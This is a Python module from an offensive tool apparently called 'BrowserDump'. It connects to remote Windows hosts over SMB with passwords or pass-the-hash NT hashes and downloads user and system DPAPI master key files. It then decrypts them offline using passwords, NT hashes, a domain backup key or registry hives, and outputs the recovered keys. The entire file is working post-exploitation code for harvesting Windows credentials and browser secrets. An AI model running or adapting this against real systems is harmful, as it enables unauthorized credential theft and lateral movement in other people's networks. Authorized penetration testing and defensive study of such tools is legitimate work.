"""BrowserDump — Unified master keys module (download + convert).

Combines masterkeys/mk_download.py and masterkeys/mk_convert.py functionality.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "modules"))

from masterkeys.mk_convert import (  # noqa: E402, F401
    parse_masterkey_file,
    full_key_to_sha1,
    decrypt_with_user_password,
    decrypt_with_nt_hash,
    decrypt_with_backup_key,
    decrypt_with_dpapi_system_keys,
    get_dpapi_system_from_hives,
    enumerate_masterkey_files,
)

from masterkeys.mk_download import (  # noqa: E402, F401
    establish_smb_connection,
    enumerate_user_masterkeys,
    enumerate_system_masterkeys,
    download_file,
)


def download(
    host: str,
    username: str,
    password: str,
    domain: str = "",
    hashes: str = "",
    output_dir: str | Path | None = None,
    usermasterkeys: bool = True,
    systemkeys: bool = True,
    target_user: str | None = None,
) -> Path:
    """Download raw DPAPI master key files from a host via SMB.

    Returns the output directory path.
    """
    import argparse

    output_path = Path(output_dir) if output_dir else Path("masterkeys_%s" % host)

    # Build a minimal args namespace for establish_smb_connection
    args = argparse.Namespace(
        username=username,
        password=password,
        domain=domain,
        hashes=hashes,
    )

    conn = establish_smb_connection(host, args)

    all_results = []
    if usermasterkeys:
        all_results.extend(enumerate_user_masterkeys(conn, host, target_user))
    if systemkeys:
        all_results.extend(enumerate_system_masterkeys(conn, host))

    ok = 0
    for owner, sid, guid, remote, local_rel in all_results:
        local_path = output_path / local_rel
        if download_file(conn, remote, local_path):
            ok += 1

    conn.close()
    print("[*] Downloaded: %d / %d master key files to %s" % (ok, len(all_results), output_path))
    return output_path


def convert(
    export_dir: str | Path,
    password: str | None = None,
    nthash: str | None = None,
    pvk: str | None = None,
    system_hive: str | None = None,
    security_hive: str | None = None,
    dpapi_system_hex: str | None = None,
    user_filter: str | None = None,
    output: str | None = None,
    verbose: bool = False,
) -> list[str]:
    """Offline DPAPI master key decryption from dploot -export-dir output.

    Returns list of '{GUID}:hex' lines.
    """
    from binascii import hexlify, unhexlify

    export_dir = Path(export_dir)
    if not export_dir.is_dir():
        raise FileNotFoundError("Directory not found: %s" % export_dir)

    mode = None
    pvk_data = None
    nthash_bytes = None
    machine_key = user_key = None

    if password:
        mode = "password"
    elif nthash:
        mode = "nthash"
        raw = nthash
        if raw.startswith("0x"):
            raw = raw[2:]
        raw = raw.replace(":", "")
        nthash_bytes = unhexlify(raw)
    elif pvk:
        mode = "pvk"
        pvk_data = Path(pvk).read_bytes()
    elif system_hive and security_hive:
        mode = "hives"
        machine_key, user_key = get_dpapi_system_from_hives(system_hive, security_hive)
    elif dpapi_system_hex:
        mode = "dpapi_hex"
        raw = dpapi_system_hex
        if raw.startswith("0x"):
            raw = raw[2:]
        raw_bytes = unhexlify(raw)
        machine_key = raw_bytes[:20]
        user_key = raw_bytes[20:40]
    else:
        raise ValueError("No decryption method specified")

    entries = list(enumerate_masterkey_files(export_dir, user_filter))
    if not entries:
        raise FileNotFoundError("No master key files found in %s" % export_dir)

    results = []
    for sid, guid, fpath, username in sorted(entries, key=lambda x: (x[3], x[1])):
        try:
            data = fpath.read_bytes()
            mk, bkmk, dk = parse_masterkey_file(data)
        except Exception:
            continue

        dec = None
        if mode == "password":
            dec = decrypt_with_user_password(mk, bkmk, sid, password)
        elif mode == "nthash":
            dec = decrypt_with_nt_hash(mk, bkmk, sid, nthash_bytes)
        elif mode == "pvk":
            dec = decrypt_with_backup_key(dk, pvk_data)
        elif mode in ("hives", "dpapi_hex"):
            dec = decrypt_with_dpapi_system_keys(mk, bkmk, machine_key, user_key, sid)

        if dec:
            sha1_hex = full_key_to_sha1(dec)
            line = "{%s}:%s" % (guid, sha1_hex)
            results.append(line)
            if verbose:
                print("[+] %s -> %s" % (guid, sha1_hex))

    if output:
        with open(output, "w") as f:
            for line in results:
                f.write(line + "\n")
        print("[*] Saved %d keys to: %s" % (len(results), output))

    return results
